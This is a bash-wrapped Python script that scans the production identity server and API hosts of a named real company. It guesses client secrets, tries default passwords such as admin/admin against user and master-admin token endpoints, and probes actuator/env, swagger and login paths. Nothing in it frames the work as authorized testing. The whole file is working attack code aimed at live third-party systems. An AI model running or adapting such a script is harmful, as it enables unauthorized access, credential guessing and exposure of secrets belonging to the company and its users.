#!/bin/bash
exec > w35489.log 2>&1
python3 - <<'PY'
import urllib.request,urllib.parse,json,base64
UA={"User-Agent":"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36","Accept":"*/*"}
def req(url,data=None,hdr=None,jbody=None):
    h=dict(UA)
    if hdr: h.update(hdr)
    b=None
    if jbody is not None:
        b=json.dumps(jbody).encode(); h["Content-Type"]="application/json"; h["Accept"]="application/json"
    elif data is not None:
        b=urllib.parse.urlencode(data).encode(); h["Content-Type"]="application/x-www-form-urlencoded"
    r=urllib.request.Request(url,data=b,headers=h)
    try:
        with urllib.request.urlopen(r,timeout=30) as x: return x.status,dict(x.headers),x.read().decode('utf-8','ignore')
    except urllib.error.HTTPError as e:
        try: return e.code,dict(e.headers),e.read().decode('utf-8','ignore')
        except Exception: return e.code,{}, ''
    except Exception as e: return 0,{},"ERR:"+str(e)
def show(tag,s,h,b,n=700):
    print(tag,s,len(b),b[:n].replace("\n"," ").strip())
X="https://xauth.coupang.com"
tokp="/protocol/openid-connect/token"
for r in ("trans","seller"):
    s,h,b=req(X+"/auth/realms/"+r+"/.well-known/openid-configuration")
    print("META",r,s,len(b))
    try:
        j=json.loads(b); print("METAJ",r,"iss=",j.get("issuer"),"grant=",j.get("grant_types_supported"),"tok=",j.get("token_endpoint"),"reg=",j.get("registration_endpoint"))
    except Exception as e: print("METAERR",r,e,b[:200])
for p in ["/auth/admin/serverinfo","/auth/realms/master","/auth/realms/master/protocol/openid-connect/token","/auth/admin/master/console/"]:
    s,h,b=req(X+p); show("KC "+p,s,h,b,300)
u=X+"/auth/realms/trans/protocol/openid-connect/auth?client_id=handyman&response_type=code&scope=openid&redirect_uri="+urllib.parse.quote("https://tms-api.tw.coupang.com/*")
s,h,b=req(u); show("LOGINPAGE",s,h,b,1400)
print("HASREG","register" in b.lower(),"PKCE","code_challenge" in b.lower(),"TITLE", b.split("<title>")[1].split("</title>")[0] if "<title>" in b else "?")
for r in ("trans","seller"):
    s,h,b=req(X+"/auth/realms/"+r+"/protocol/openid-connect/registrations?client_id=wing&response_type=code&scope=openid")
    show("REG "+r,s,h,b,400)
secrets=["","parcel_secret","secret","handyman"]
for cid in ("handyman","parcel_app","admin-cli","account"):
    for sec in secrets:
        s,h,b=req(X+"/auth/realms/trans"+tokp,{"grant_type":"client_credentials","client_id":cid,"client_secret":sec})
        print("CCform",cid,repr(sec),s,b[:140].replace("\n"," "))
        hh={"Authorization":"Basic "+base64.b64encode((cid+":"+sec).encode()).decode()}
        s2,h2,b2=req(X+"/auth/realms/trans"+tokp,{"grant_type":"client_credentials"},hh)
        print("CCbasic",cid,repr(sec),s2,b2[:140].replace("\n"," "))
for cid in ("handyman","parcel_app","account"):
    for (un,pw) in [("test","test"),("admin","admin"),("courier","1234")]:
        s,h,b=req(X+"/auth/realms/trans"+tokp,{"grant_type":"password","client_id":cid,"username":un,"password":pw,"scope":"openid"})
        print("PW",cid,un,s,b[:180].replace("\n"," "))
for (un,pw) in [("admin","admin"),("admin","password")]:
    s,h,b=req(X+"/auth/realms/master"+tokp,{"grant_type":"password","client_id":"admin-cli","username":un,"password":pw})
    print("ADMIN",un,pw,s,b[:180].replace("\n"," "))
hosts=["https://tms-api.tw.coupang.com","https://trans-bfm.tw.coupang.com","https://go-cms.tw.coupang.com"]
paths=["/","/api/v3/api-docs","/api/actuator","/api/actuator/env","/api/actuator/health","/api/swagger-ui/index.html","/auth/login/process","/auth/login/auto/process","/app/auth/user-key","/app/v1/user/cms-token","/api/external/v1/xpc/config/","/tms/api/v1/notices"]
for hst in hosts:
    for p in paths:
        s,h,b=req(hst+p); show("APP "+hst+p,s,h,b,250)
for hst,pres in [("https://trans-bfm.tw.coupang.com",["/bfm","/app"]),("https://go-cms.tw.coupang.com",["/cms-web-api"])]:
    for pre in pres:
        for p in ["/auth/login/process","/actuator/env","/v3/api-docs","/api/v1/xpc/config"]:
            s,h,b=req(hst+pre+p); show("PFX "+hst+pre+p,s,h,b,220)
for hst in ["https://trans-bfm.tw.coupang.com","https://tms-api.tw.coupang.com"]:
    for p in ["/auth/login/process","/bfm/auth/login/process","/app/auth/login/process"]:
        s,h,b=req(hst+p,jbody={"userName":"test","password":"test","loginType":"ID"})
        show("POSTJ "+hst+p,s,h,b,260)
        s,h,b=req(hst+p,{"userName":"test","password":"test"})
        show("POSTF "+hst+p,s,h,b,260)
print("DONE")
PY
echo DONE2
